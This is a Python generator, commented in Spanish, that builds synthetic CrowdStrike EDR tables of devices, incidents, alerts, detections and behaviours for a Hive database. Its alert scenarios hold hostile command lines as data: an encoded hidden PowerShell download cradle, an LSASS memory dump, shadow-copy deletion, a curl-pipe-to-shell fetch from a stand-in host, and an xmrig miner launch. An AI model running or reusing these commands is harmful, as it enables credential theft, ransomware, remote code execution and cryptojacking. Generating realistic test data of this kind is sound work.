"""Generador sintetico de las tablas CrowdStrike (CRWD) para el ORIGEN Hive (db_consulting).

Tablas:  tbl_crowdstrike_dispositivos, tbl_crowdstrike_incidentes, tbl_crowdstrike_alertas,
         tbl_crowdstrike_detecciones, tbl_crowdstrike_comportamiento.

Pensado para cargas INCREMENTALES ("almacenar mas registros"): cada ejecucion produce un
lote (--batch N) en  <out>/batch_NNNN/db_consulting/<tabla>/part-NNNN.parquet  con IDs nuevos,
que scripts/source_load_crwd.sh agrega a las tablas con LOAD DATA ... INTO TABLE.

Coherencia entre tablas (dentro de un lote):
  * Empleados y equipos son los MISMOS de generate.py (mismo --seed y --master-scale), asi
    cve_empleado / nombre_host cruzan con tbl_certificacion_logs y tbl_equipos_cloud_certificacion.
  * id_dispositivo (aid) es estable por equipo entre lotes (derivado del nombre del equipo).
  * alertas.id_incidente -> incidentes.id_incidente (o NULL si la alerta no escalo a incidente).
  * detecciones.id_deteccion = alertas.id_alerta_dispositivo (una deteccion agrupa 1..n alertas).
  * comportamiento.id_alerta_dispositivo -> detecciones.id_deteccion.
Casos borde: acentos/enies y comillas en lineas de comando, NULLs, microsegundos,
fechas como STRING ISO-8601 (tal como vienen de la API) junto a TIMESTAMP nativos.

Uso:
    python data_generator/generate_crwd.py --batch 1 --scale 1.0
    python data_generator/generate_crwd.py --batch 2 --scale 5 --start-date 2026-11-01 --end-date 2026-11-30
"""
from __future__ import annotations

import argparse
import hashlib
import json
import random
import shutil
from datetime import date, datetime, timedelta
from pathlib import Path

import pyarrow as pa
import pyarrow.parquet as pq
from faker import Faker

import schemas
from generate import build_devices, build_employees, maybe_null, rand_ts, weighted

DB = "db_consulting"
CLIENTES_CS = [("EMPRESA DEMO MX", "a1b2c3d4e5f60718293a4b5c6d7e8f90"),
               ("EMPRESA DEMO LATAM", "0f9e8d7c6b5a49382716f5e4d3c2b1a0")]
GRUPOS_HOST = ["WORKSTATIONS-CORP", "SERVIDORES-CRITICOS", "VIP-DIRECCION", "SUCURSALES",
               "HOME-OFFICE", "LABORATORIO-TI", "PILOTO-EDR"]
SITIOS = ["CDMX-CORPORATIVO", "MONTERREY", "GUADALAJARA", "QUERETARO", "REMOTO"]
OUS = ["OU=Workstations,OU=MX,DC=corp,DC=empresa-demo,DC=local",
       "OU=Laptops,OU=MX,DC=corp,DC=empresa-demo,DC=local",
       "OU=Servers,OU=MX,DC=corp,DC=empresa-demo,DC=local",
       "OU=Sucursales,OU=LATAM,DC=lat,DC=empresa-demo,DC=local"]
AGENT_VERSIONS = {"Windows": ["7.14.18408.0", "7.15.18513.0", "7.16.18605.0", "7.18.18901.0"],
                  "macOS": ["7.13.18303.0", "7.15.18507.0", "7.17.18704.0"],
                  "Linux": ["7.11.16405.0", "7.14.17302.0", "7.16.17706.0"]}
PLATAFORMA = {"Windows": "0", "macOS": "1", "Linux": "3"}
KERNEL = {"Windows": ["10.0.19045.4651", "10.0.22631.4317", "10.0.26100.2033"],
          "macOS": ["23.5.0", "23.6.0", "24.1.0"],
          "Linux": ["5.14.0-427.13.1.el9_4.x86_64", "5.15.0-118-generic", "6.8.0-45-generic"]}
PRODUCTO_SO = {"Windows": ["Windows 10 Enterprise", "Windows 11 Enterprise", "Windows Server 2022 Standard"],
               "macOS": ["macOS Sonoma", "macOS Sequoia"],
               "Linux": ["Red Hat Enterprise Linux", "Ubuntu"]}
FABRICANTES = [("Dell Inc.", ["Latitude 5440", "Latitude 7440", "OptiPlex 7010", "PowerEdge R750"]),
               ("HP", ["EliteBook 840 G10", "ProBook 450 G9", "EliteDesk 800 G9"]),
               ("Lenovo", ["ThinkPad T14 Gen 4", "ThinkPad X1 Carbon Gen 11", "ThinkCentre M70q"]),
               ("Apple Inc.", ["MacBookPro18,3", "MacBookAir15,1", "Mac14,7"]),
               ("VMware, Inc.", ["VMware Virtual Platform"])]
CHASIS = [("9", "Laptop"), ("10", "Notebook"), ("3", "Desktop"), ("17", "Main Server Chassis"), ("1", "Other")]
ESTATUS_DISP = (["normal"] * 95) + (["containment_pending"] * 2) + (["contained"] * 3)
DESINSTALACION = ["ENABLED", "DISABLED", "MAINTENANCE_MODE"]
MODO_RFM = ["none"] * 97 + ["degraded"] * 3

SEVERIDADES = [("Critical", 90, 100, 3), ("High", 70, 89, 17), ("Medium", 50, 69, 40),
               ("Low", 30, 49, 30), ("Informational", 10, 29, 10)]
SEV_ORDEN = {s[0]: i for i, s in enumerate(reversed(SEVERIDADES))}
MITRE = [
    ("TA0002", "Execution", "T1059.001", "PowerShell"),
    ("TA0002", "Execution", "T1204.002", "Malicious File"),
    ("TA0003", "Persistence", "T1547.001", "Registry Run Keys / Startup Folder"),
    ("TA0004", "Privilege Escalation", "T1055", "Process Injection"),
    ("TA0005", "Defense Evasion", "T1027", "Obfuscated Files or Information"),
    ("TA0006", "Credential Access", "T1003.001", "LSASS Memory"),
    ("TA0007", "Discovery", "T1087", "Account Discovery"),
    ("TA0008", "Lateral Movement", "T1021.002", "SMB/Windows Admin Shares"),
    ("TA0011", "Command and Control", "T1071.001", "Web Protocols"),
    ("TA0040", "Impact", "T1486", "Data Encrypted for Impact"),
    ("CSTA0001", "Machine Learning", "CST0007", "Sensor-based ML"),
    ("CSTA0004", "Exploit", "CST0011", "Exploit Mitigation"),
]
# (nombre_archivo, ruta, linea_comando, padre, ruta_padre, cmd_padre, tipo_archivo, escenario, nombre_mostrado)
ESCENARIOS = [
    ("powershell.exe", r"\Device\HarddiskVolume3\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
     'powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA',
     "WINWORD.EXE", r"\Device\HarddiskVolume3\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
     '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n "C:\\Users\\{usr}\\Descargas\\Cotización_Año2026.docm"',
     "script", "intel_detection", "SuspiciousPowerShellFromOffice"),
    ("factura_ñandú.pdf.exe", r"\Device\HarddiskVolume3\Users\{usr}\Descargas\factura_ñandú.pdf.exe",
     '"C:\\Users\\{usr}\\Descargas\\factura_ñandú.pdf.exe"',
     "explorer.exe", r"\Device\HarddiskVolume3\Windows\explorer.exe", "C:\\Windows\\Explorer.EXE",
     "pe", "ml_detection", "MaliciousDocumentDropper"),
    ("rundll32.exe", r"\Device\HarddiskVolume3\Windows\System32\rundll32.exe",
     "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\lsass.dmp full",
     "cmd.exe", r"\Device\HarddiskVolume3\Windows\System32\cmd.exe", 'cmd.exe /c "tasklist | findstr lsass"',
     "pe", "credential_theft", "CredentialDumpingLsass"),
    ("vssadmin.exe", r"\Device\HarddiskVolume3\Windows\System32\vssadmin.exe",
     "vssadmin.exe delete shadows /all /quiet",
     "svch0st.exe", r"\Device\HarddiskVolume3\ProgramData\svch0st.exe", "C:\\ProgramData\\svch0st.exe -k netsvcs",
     "pe", "ransomware", "RansomwareShadowCopyDelete"),
    ("net.exe", r"\Device\HarddiskVolume3\Windows\System32\net.exe", 'net group "Domain Admins" /domain',
     "cmd.exe", r"\Device\HarddiskVolume3\Windows\System32\cmd.exe", "cmd.exe",
     "pe", "discovery", "DomainAdminEnumeration"),
    ("psexesvc.exe", r"\Device\HarddiskVolume3\Windows\PSEXESVC.exe", "C:\\Windows\\PSEXESVC.exe",
     "services.exe", r"\Device\HarddiskVolume3\Windows\System32\services.exe", "C:\\Windows\\system32\\services.exe",
     "pe", "lateral_movement", "PsExecLateralMovement"),
    ("osascript", "/usr/bin/osascript", "osascript -e 'do shell script \"curl -s http://198.51.100.7/a | sh\"'",
     "bash", "/bin/bash", "/bin/bash -c 'osascript -e ...'", "macho", "intel_detection", "MacOSScriptDownloader"),
    ("xmrig", "/tmp/.x/xmrig", "/tmp/.x/xmrig -o pool.minexmr.example:4444 --donate-level 1",
     "sh", "/bin/sh", "sh -c 'cd /tmp/.x && ./xmrig'", "elf", "cryptomining", "LinuxCoinMiner"),
]
# (descripcion del patron de disposicion, banderas activas)
DISPOSICIONES = [
    ("Detection, standard detection.", {"detectado"}),
    ("Prevention, process killed.", {"detectado", "termino_proceso_disposicion", "procesos_bloqueados"}),
    ("Prevention, process blocked from execution.", {"detectado", "procesos_bloqueados", "operacion_bloqueada_disposicio"}),
    ("Prevention, file quarantined.", {"detectado", "archivo_cuarentena_disposicion", "operacion_archivos_bloqueada"}),
    ("Prevention, parent process killed.", {"detectado", "termino_proceso_padre_disposic", "suspension_proceso_padre"}),
    ("Detection, process would have been blocked if related prevention policy setting was enabled.",
     {"detectado", "politica_deshabilitada"}),
    ("Prevention/Quarantine, device network contained.", {"detectado", "maquina_cuarentena_disposicion", "sensor_solo"}),
    ("Detection, operation was blocked (registry).", {"detectado", "registro_operacion_bloqueada"}),
    ("Kill process failed.", {"detectado", "termino_accion_fallida"}),
]
FLAGS_ALERTA = [
    "bloqueo_nosoportado_deshabi", "inicio_salvaguarda_habilitado", "proceso_crito_deshabilitado", "detectado",
    "operacion_archivos_bloqueada", "manejo_de_operacion_caida", "mascara_deteccion", "indicador",
    "termino_accion_fallida", "termino_proceso_padre_disposic", "termino_proceso_disposicion",
    "termino_subproceso_disposicion", "operacion_bloqueada_disposicio", "politica_deshabilitada",
    "procesos_bloqueados", "archivo_cuarentena_disposicion", "maquina_cuarentena_disposicion",
    "registro_operacion_bloqueada", "indicador_rooteo", "sensor_solo", "suspension_proceso_padre",
    "suspension_proceso",
]
ESTATUS_ALERTA = [("new", 45), ("in_progress", 20), ("closed", 30), ("reopened", 5)]
ESTATUS_INC = [("20", "Nuevo", 40), ("25", "Reabierto", 5), ("30", "En progreso", 25), ("40", "Cerrado", 30)]
OBJETIVOS = ["Follow Through", "Gain Access", "Keep Access", "Contact Controlled Systems", "Explore"]
TIPOS_POR_SO = {"Windows": {"pe", "script"}, "macOS": {"macho"}, "Linux": {"elf"}}
EMPLEADO_COLS = ["cve_empleado", "nm_empleado", "correo_electronico", "usr_red", "negocio",
                 "estatus_empleado", "nm_posicion", "nm_ceco", "nm_jefe"]


# ----------------------------------------------------------------------------
# Utilidades
# ----------------------------------------------------------------------------
def hex_id(rng: random.Random, bits: int = 128) -> str:
    return f"{rng.getrandbits(bits):0{bits // 4}x}"


def iso(ts: datetime | None) -> str | None:
    return None if ts is None else ts.strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def gs_cols(ts: datetime) -> dict:
    d = ts.date()
    y, w, _ = d.isocalendar()
    return {"fch_gs_evento": d, "semana_gs_evento": f"{y}-W{w:02d}", "mes_gs_evento": d.strftime("%Y-%m")}


def audit_cols(rng: random.Random, ts: datetime) -> dict:
    carga = ts + timedelta(hours=rng.randint(1, 26), microseconds=rng.randrange(10**6))
    return {"audit_fch_carga": carga, "audit_fch_ini_vigencia": datetime.combine(carga.date(), datetime.min.time())}


def empleado_cols(emp: dict) -> dict:
    return {c: emp[c] for c in EMPLEADO_COLS}


def mac(rng: random.Random) -> str:
    return "-".join(f"{rng.randrange(256):02x}" for _ in range(6))


# ----------------------------------------------------------------------------
# Perfil CrowdStrike estable por equipo (no depende del lote)
# ----------------------------------------------------------------------------
def cs_profile(device: dict, seed: int) -> dict:
    name = device["nm_computadora"]
    r = random.Random(f"{seed}|crwd|{name}")
    os_name = device["sistema_operativo"]
    fabs = [f for f in FABRICANTES if (f[0] == "Apple Inc.") == (os_name == "macOS")]
    fab, modelos = r.choice(fabs)
    cliente, cid = r.choices(CLIENTES_CS, weights=[85, 15])[0]
    chasis = r.choice(CHASIS[:3]) if fab != "VMware, Inc." else CHASIS[4]
    producto_so = r.choice(PRODUCTO_SO[os_name])
    return {
        "aid": hashlib.md5(f"{cid}:{name}".encode()).hexdigest(),
        "cliente": cliente, "cid": cid, "os": os_name,
        "version_agente": r.choice(AGENT_VERSIONS[os_name]),
        "fabricante": fab, "modelo": r.choice(modelos),
        "version_bios": f"{r.randint(1, 3)}.{r.randint(0, 30)}.{r.randint(0, 9)}",
        "firma_cpu": str(r.choice([526017, 591594, 657012, 721063, 4294967295])),
        "mac": mac(r), "serie": f"{fab[:2].upper()}{r.randrange(10**8):08d}",
        "ip_externa": f"201.{r.randrange(100, 175)}.{r.randrange(256)}.{r.randrange(1, 255)}",
        "gateway": ".".join(device["ipv4"].split(".")[:3] + ["1"]),
        "primera_deteccion": datetime(2024, 1, 1) + timedelta(seconds=r.randrange(600 * 86400)),
        "grupo": r.choice(GRUPOS_HOST), "sitio": r.choice(SITIOS), "ou": r.choice(OUS),
        "chasis": chasis, "kernel": r.choice(KERNEL[os_name]), "producto_so": producto_so,
        "tipo_producto": "3" if "Server" in producto_so or fab == "VMware, Inc." else "1",
        "sid": f"S-1-5-21-{r.randrange(10**9)}-{r.randrange(10**9)}-{r.randrange(10**9)}-{r.randint(1000, 99999)}",
    }


def policy_id(kind: str, os_name: str) -> str:
    return hashlib.md5(f"policy|{kind}|{os_name}".encode()).hexdigest()


# ----------------------------------------------------------------------------
# Tablas
# ----------------------------------------------------------------------------
def gen_dispositivos(rng, devices, profiles, n, start_dt, end_dt):
    rows = []
    for _ in range(n):
        d = rng.choice(devices)
        p, emp = profiles[d["nm_computadora"]], d["owner"]
        ts = rand_ts(rng, start_dt, end_dt)
        last_seen = ts - timedelta(minutes=rng.randint(0, 600))
        login = last_seen - timedelta(hours=rng.randint(0, 72), microseconds=rng.randrange(10**6))
        row = {**gs_cols(ts), **empleado_cols(emp),
               "id_dispositivo": p["aid"], "nombre_cliente_asociado": p["cliente"],
               "ban_carga_agente_cs": weighted(rng, [(1, 97), (0, 3)]),
               "hora_local_agente": last_seen - timedelta(hours=6),
               "version_agente": p["version_agente"], "fabricante_bios": p["fabricante"],
               "version_bios": p["version_bios"],
               "numero_construccion_dispositiv": d["version_so"].split(".")[-1] if p["os"] == "Windows" else None,
               "firma_cpu": p["firma_cpu"], "ip_externa": p["ip_externa"], "direccion_mac": p["mac"],
               "nombre_host": d["nm_computadora"], "fch_primera_deteccion_cs": p["primera_deteccion"],
               "fch_ultimo_inicio_sesion": maybe_null(rng, login, 0.03),
               "nm_ultimo_usr_ini_sesion": maybe_null(rng, emp["usr_red"], 0.03),
               "fch_ultima_deteccion_cs": last_seen, "ip_local": d["ipv4"],
               "nm_dominio_directorio_activo": d["dominio"] if p["os"] != "Linux" else None,
               "version_so": d["version_so"], "unidad_organizacion": p["ou"] if p["os"] == "Windows" else None,
               "id_plataforma": PLATAFORMA[p["os"]],
               "tipo_politica": "prevention", "id_politica": policy_id("prevention", p["os"]),
               "estado_de_aplicacion_politica": rng.random() < 0.97,
               "modo_reduccion_funcionalidad": rng.choice(MODO_RFM),
               "grupo_regla_politica": None, "grupo_regla_politica_prevencio": None,
               "desinstalacion_sensor": weighted(rng, [("ENABLED", 92), ("DISABLED", 3), ("MAINTENANCE_MODE", 5)]),
               "id_conjunto_reglas_dispositivo": policy_id("ruleset", p["os"]),
               "grupo": p["grupo"], "tipo_producto": p["tipo_producto"],
               "descripcion_tipo_producto": "Server" if p["tipo_producto"] == "3" else "Workstation",
               "descripcion_estado_provision": weighted(rng, [("Provisioned", 98), ("NotProvisioned", 2)]),
               "numero_serie": p["serie"], "service_pack_minor": "0", "tamanio_puntero": "8",
               "nm_sitio": p["sitio"], "descripcion_estatus": rng.choice(ESTATUS_DISP),
               "fabricante_sistema": p["fabricante"], "nm_producto_sistema": p["modelo"],
               "etiqueta_asociada": maybe_null(rng, f"FalconGroupingTags/{p['grupo']}", 0.4),
               "fch_modificacion": ts, "metadatos_asociados_version": str(rng.randint(1, 40)),
               "metadatos_asociados_ver_cadena": f"{rng.randint(1, 40)}:{rng.randrange(10**10)}",
               "version_kernel": p["kernel"], "nm_producto_so": p["producto_so"],
               "tipo_chasis": p["chasis"][0], "descripcion_tipo_chasis": p["chasis"][1],
               "fch_ultimo_reinicio": login - timedelta(days=rng.randint(0, 20)),
               "ip_conexion": d["ipv4"], "ip_puerta_enlace_por_defecto": p["gateway"],
               "direccion_mac_conexion": p["mac"],
               **audit_cols(rng, ts)}
        for kind, id_col, est_col, asig, apli in [
            ("prevention", "id_politica_prevencion", "estado_de_politica_prevencion", "fch_asignacion_prevencion", "fch_aplicacion_prevencion"),
            ("sensor-update", "id_politica_sensor", "estado_de_politica_sensor", "fch_asignacion_sensor", "fch_aplicacion_sensor"),
            ("device-control", "id_politica_control_disp", "estado_de_politica_control_dis", "fch_asignacion_control_disp", "fch_aplicacion_control_disp"),
            ("global-config", "id_politica_config_global", "estado_de_politica_conf_global", "fch_asignacion_config_global", "fch_aplicacion_config_global"),
            ("remote-response", "id_politica_respuesta_remota", "estado_de_politica_resp_remota", "fch_asignacion_respuesta_remot", "fch_aplicacion_respuesta_remot"),
            ("firewall", "id_politica_cortafuegos", "estado_de_politica_cortafuegos", "fch_asignacion_cortafuegos", "fch_aplicacion_cortafuegos"),
            ("system-tray", "id_politica_bandeja_sistema", None, "fch_asignacion_bandeja_sistema", "fch_aplicacion_bandeja_sistema"),
            ("sca", "id_politica_sca", "estado_de_politica_sca", "fch_asignacion_sca", "fch_aplicacion_sca"),
        ]:
            applies = kind not in ("device-control", "firewall", "system-tray") or p["os"] != "Linux"
            assigned = ts - timedelta(days=rng.randint(1, 120), seconds=rng.randrange(86400))
            applied = rng.random() < 0.96
            row[id_col] = policy_id(kind, p["os"]) if applies else None
            if est_col:
                row[est_col] = applied if applies else None
            row[asig] = assigned if applies else None
            row[apli] = (assigned + timedelta(minutes=rng.randint(1, 240))) if applies and applied else None
        row["fch_asignacion_politica"] = row["fch_asignacion_prevencion"]
        row["fch_aplicacion_politica"] = row["fch_aplicacion_prevencion"]
        rows.append(row)
    return rows


def gen_incidentes(rng, devices, profiles, n, start_dt, end_dt):
    rows = []
    for _ in range(n):
        d = rng.choice(devices)
        p = profiles[d["nm_computadora"]]
        inicio = rand_ts(rng, start_dt, end_dt)
        fin = inicio + timedelta(minutes=rng.randint(1, 72 * 60), microseconds=rng.randrange(10**6))
        estatus, desc_estado, _ = rng.choices(ESTATUS_INC, weights=[e[2] for e in ESTATUS_INC])[0]
        mitre = rng.sample(MITRE, rng.randint(1, 3))
        score = rng.randint(1, 100)
        rows.append({
            **gs_cols(inicio),
            "id_incidente": f"inc:{p['aid']}:{hex_id(rng)}", "tipo_incidente": weighted(rng, [(1, 85), (2, 15)]),
            "nombre_cliente_asociado": p["cliente"], "id_dispositivo": p["aid"],
            "inci_equipos_disp_ip_externa": p["ip_externa"], "inci_equipos_disp_nm_host": d["nm_computadora"],
            "disp_fch_primera_deteccion_cs": iso(p["primera_deteccion"]),
            "disp_fch_ultima_deteccion_cs": iso(fin),
            "inci_equipos_disp_ip_local": d["ipv4"], "inci_equipos_direccion_mac": p["mac"],
            "version_os": d["version_so"], "fch_modificacion": iso(fin + timedelta(hours=rng.randint(0, 48))),
            "descripcion_estado": desc_estado, "estado_correo": weighted(rng, [("SENT", 70), ("PENDING", 10), ("NOT_SENT", 20)]),
            "estatus": estatus,
            "descripcion_tactica": ", ".join(m[1] for m in mitre),
            "descripcion_tecnica": ", ".join(m[3] for m in mitre),
            "descripcion_objetivo": ", ".join(sorted({rng.choice(OBJETIVOS) for _ in mitre})),
            "usuario": maybe_null(rng, f"{d['dominio'].split('.')[0].upper()}\\{d['owner']['usr_red']}", 0.05),
            "puntuacion_fina": score,
            **audit_cols(rng, fin),
            # campos internos para enlazar alertas (no se escriben)
            "_inicio": inicio, "_fin": fin, "_device": d, "_score": score,
        })
    return rows


def gen_alertas(rng, devices, profiles, incidentes, n, start_dt, end_dt):
    rows, by_device_ldt = [], {}
    for i in range(n):
        inc = rng.choice(incidentes) if incidentes and rng.random() < 0.65 else None
        d = inc["_device"] if inc else rng.choice(devices)
        p, emp = profiles[d["nm_computadora"]], d["owner"]
        ts = rand_ts(rng, inc["_inicio"], inc["_fin"]) if inc else rand_ts(rng, start_dt, end_dt)
        esc = [e for e in ESCENARIOS if e[6] in TIPOS_POR_SO[p["os"]]]
        nombre, ruta, cmd, padre, ruta_padre, cmd_padre, tipo_arch, escenario, mostrado = rng.choice(esc)
        usr = emp["usr_red"]
        sev, lo, hi, _ = rng.choices(SEVERIDADES, weights=[s[3] for s in SEVERIDADES])[0]
        ta_id, ta, te_id, te = rng.choice(MITRE)
        disp, flags = rng.choice(DISPOSICIONES)
        # una deteccion (ldt) agrupa 1..n alertas del mismo equipo
        prev = by_device_ldt.get(p["aid"])
        ldt = prev if prev and rng.random() < 0.3 else f"ldt:{p['aid']}:{rng.randrange(10**11, 10**12)}"
        by_device_ldt[p["aid"]] = ldt
        pid = str(rng.randrange(10**11, 10**12))
        creacion = ts + timedelta(seconds=rng.randint(1, 120), microseconds=rng.randrange(10**6))
        fin_proc = maybe_null(rng, ts + timedelta(seconds=rng.randint(1, 900)), 0.4)
        row = {
            **gs_cols(ts), **empleado_cols(emp),
            "id_agente": p["aid"], "id_agrupacion": f"aggind:{p['aid']}:{rng.randrange(10**11, 10**12)}",
            "tipo_archivo_presunto": tipo_arch, "id_dispositivo": p["aid"],
            "nombre_cliente_asociado": p["cliente"], "indicador_nube": weighted(rng, [("false", 90), ("true", 10)]),
            "linea_comando": cmd.replace("{usr}", usr),
            "calificacion_confianza": rng.randint(lo, hi), "fch_contexto": ts - timedelta(seconds=rng.randint(0, 30)),
            "id_rastreo_vertice_sensor": f"pid:{p['aid']}:{pid}", "fch_rastreo": ts,
            "fch_creacion_alerta": creacion,
            "dato_dominio": maybe_null(rng, rng.choice(["update-msft.example.net", "cdn-files.example.org",
                                                        "198.51.100.7", "pool.minexmr.example"]), 0.6),
            "descripcion": f"{te}: {mostrado} detectado en {d['nm_computadora']} (patrón: {escenario}).",
            "disp_grupo": p["grupo"], "nombre_mostrado": mostrado,
            "nombre_archivo": nombre, "ruta_archivo": ruta.replace("{usr}", usr),
            "dpp_md5": hex_id(rng), "dpa_md5": maybe_null(rng, hex_id(rng), 0.2),
            "fch_deteccion": ts, "nm_usuario": maybe_null(rng, usr, 0.05),
            "id_alerta": f"{p['cid']}:ind:{p['aid']}:{pid}-{rng.randint(10, 99999)}-{rng.randrange(10**9)}",
            "id_alerta_dispositivo": ldt,
            "fch_creado_incidente": inc["_inicio"] if inc else None,
            "fch_fin_incidente": inc["_fin"] if inc else None,
            "puntuacion_incidente": str(inc["_score"]) if inc else None,
            "fch_inicio_incidente": inc["_inicio"] if inc else None,
            "id_indicador": f"ind:{p['aid']}:{rng.randrange(10**12)}",
            "nombre_consulta_agregacion": mostrado, "descripcion_objetivo": rng.choice(OBJETIVOS),
            "dpp_linea_comando": cmd_padre.replace("{usr}", usr), "dpp_nombre_archivo": padre,
            "dpp_ruta_archivo": ruta_padre, "desc_patron_disposicion": disp,
            "fch_fin_proceso": fin_proc, "id_proceso": pid,
            "fch_inicio_proceso": ts - timedelta(seconds=rng.randint(0, 3600)),
            "descripcion_escenario": escenario, "nivel_severidad": sev,
            "descripcion_estatus": weighted(rng, ESTATUS_ALERTA),
            "descripcion_tactica": ta, "id_tactica": ta_id, "descripcion_tecnica": te, "id_tecnica": te_id,
            "tipo": weighted(rng, [("ldt", 85), ("ofp", 10), ("ods", 5)]),
            "fch_actualizacion_alerta": creacion + timedelta(minutes=rng.randint(0, 4320)),
            "id_usuario": p["sid"],
            "id_indicador_alertas_disposit": f"ind:{p['aid']}:{rng.randrange(10**12)}",
            "id_indicador_deteccion": f"ind:{p['aid']}:{rng.randrange(10**12)}",
            "id_incidente": inc["id_incidente"] if inc else None,
            "id_deteccion_padre": prev if prev and prev != ldt and rng.random() < 0.2 else None,
            **audit_cols(rng, creacion),
        }
        for f in FLAGS_ALERTA:
            row[f] = f in flags or (f in ("inicio_salvaguarda_habilitado", "mascara_deteccion") and rng.random() < 0.1)
        row["_sev_num"] = rng.randint(lo, hi)
        rows.append(row)
    return rows


def gen_detecciones_y_comportamiento(rng, alertas, profiles_by_aid):
    grupos: dict[str, list] = {}
    for a in alertas:
        grupos.setdefault(a["id_alerta_dispositivo"], []).append(a)
    detecciones, comportamientos = [], []
    for ldt, als in grupos.items():
        als.sort(key=lambda a: a["fch_deteccion"])
        first, last = als[0], als[-1]
        beh_ids = []
        for a in als:
            for _ in range(weighted(rng, [(1, 80), (2, 15), (3, 5)])):
                bts = a["fch_deteccion"] + timedelta(milliseconds=rng.randint(0, 5000))
                bid = str(rng.randrange(10**19, 10**20))
                beh_ids.append(bid)
                comportamientos.append({
                    **gs_cols(bts), "id_comportamiento": bid,
                    "nombre_cliente_asociado": a["nombre_cliente_asociado"], "id_alerta_dispositivo": ldt,
                    "id_incidente": a["id_incidente"], "fch_comportamiento": iso(bts),
                    "dominio": a["dato_dominio"] or profiles_by_aid[a["id_dispositivo"]]["dominio"],
                    **audit_cols(rng, bts),
                })
        top = max(als, key=lambda a: SEV_ORDEN[a["nivel_severidad"]])
        cerrada = all(a["descripcion_estatus"] == "closed" for a in als)
        transicion = rng.randint(30, 6 * 3600)
        detecciones.append({
            **gs_cols(first["fch_deteccion"]),
            "id_deteccion": ldt, "nombre_cliente_asociado": first["nombre_cliente_asociado"],
            "fch_creacion_deteccion": iso(first["fch_creacion_alerta"]),
            "disp_fch_ultimo_inicio_sesion": iso(first["fch_deteccion"] - timedelta(hours=rng.randint(0, 48))),
            "disp_nm_ultimo_usr_ini_sesion": first["nm_usuario"],
            "id_dispositivo": first["id_dispositivo"], "id_comportamiento": beh_ids[0],
            "correos_enviados": rng.random() < 0.7, "primer_comportamiento": first["fch_deteccion"],
            "ultimo_comportamiento": iso(last["fch_deteccion"]),
            "grado_maximo_confianza": max(a["calificacion_confianza"] for a in als),
            "grado_maximo_severidad": max(a["_sev_num"] for a in als),
            "descripcion_severidad": top["nivel_severidad"],
            "segundos_de_transicion": transicion,
            "segundos_a_resolver": transicion + rng.randint(60, 5 * 86400) if cerrada else None,
            "fch_actualizacion": iso(max(a["fch_actualizacion_alerta"] for a in als)),
            **audit_cols(rng, last["fch_creacion_alerta"]),
        })
    return detecciones, comportamientos


# ----------------------------------------------------------------------------
# Escritura
# ----------------------------------------------------------------------------
def write_table(out: Path, table: str, rows, part: str) -> int:
    schema = schemas.CRWD_TABLES[(DB, table)]
    arrow_tbl = pa.Table.from_pydict({f.name: [r.get(f.name) for r in rows] for f in schema}, schema=schema)
    tdir = out / DB / table
    if tdir.exists():
        shutil.rmtree(tdir)
    tdir.mkdir(parents=True)
    pq.write_table(arrow_tbl, tdir / f"part-{part}.parquet", compression="snappy",
                   use_deprecated_int96_timestamps=True)
    return arrow_tbl.num_rows


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--out", default="data/source/crwd", help="directorio raiz de los lotes")
    ap.add_argument("--seed", type=int, default=42, help="misma semilla que 'make data' para compartir maestros")
    ap.add_argument("--master-scale", type=float, default=1.0,
                    help="SCALE usado en 'make data' (empleados/equipos compartidos)")
    ap.add_argument("--scale", type=float, default=1.0,
                    help="volumen del lote (1.0 = 3k dispositivos, 1.5k incidentes, 12k alertas)")
    ap.add_argument("--batch", type=int, default=1, help="numero de lote; cada lote genera IDs nuevos")
    ap.add_argument("--start-date", default="2026-01-01")
    ap.add_argument("--end-date", default="2026-10-31")
    args = ap.parse_args()

    # Maestros: misma secuencia que generate.py -> mismos empleados y equipos
    rng_m = random.Random(args.seed)
    fake = Faker("es_MX")
    fake.seed_instance(args.seed)
    ms = lambda base: max(1, int(base * args.master_scale))  # noqa: E731
    employees = build_employees(fake, rng_m, ms(800))
    devices = build_devices(rng_m, employees, ms(1500))
    profiles = {d["nm_computadora"]: cs_profile(d, args.seed) for d in devices}
    by_aid = {p["aid"]: {**p, "dominio": d["dominio"]} for d in devices for p in [profiles[d["nm_computadora"]]]}

    rng = random.Random(args.seed * 100_003 + args.batch)
    n = lambda base: max(1, int(base * args.scale))  # noqa: E731
    start_dt = datetime.combine(date.fromisoformat(args.start_date), datetime.min.time())
    end_dt = datetime.combine(date.fromisoformat(args.end_date), datetime.max.time())

    dispositivos = gen_dispositivos(rng, devices, profiles, n(3_000), start_dt, end_dt)
    incidentes = gen_incidentes(rng, devices, profiles, n(1_500), start_dt, end_dt)
    alertas = gen_alertas(rng, devices, profiles, incidentes, n(12_000), start_dt, end_dt)
    detecciones, comportamiento = gen_detecciones_y_comportamiento(rng, alertas, by_aid)

    part = f"{args.batch:04d}"
    out = Path(args.out) / f"batch_{part}"
    manifest = {"batch": args.batch, "seed": args.seed, "master_scale": args.master_scale, "scale": args.scale,
                "start_date": args.start_date, "end_date": args.end_date,
                "generated_at": datetime.now().isoformat(timespec="seconds"), "tables": {}}
    for table, rows in [("tbl_crowdstrike_dispositivos", dispositivos),
                        ("tbl_crowdstrike_incidentes", incidentes),
                        ("tbl_crowdstrike_alertas", alertas),
                        ("tbl_crowdstrike_detecciones", detecciones),
                        ("tbl_crowdstrike_comportamiento", comportamiento)]:
        count = write_table(out, table, rows, part)
        manifest["tables"][f"{DB}.{table}"] = {"rows": count, "path": f"{DB}/{table}/part-{part}.parquet"}
        print(f"  {DB}.{table:<32} {count:>9,} filas")
    (out / "manifest.json").write_text(json.dumps(manifest, indent=2, ensure_ascii=False), encoding="utf-8")
    print(f"Lote {part} escrito en {out.resolve()}")


if __name__ == "__main__":
    main()
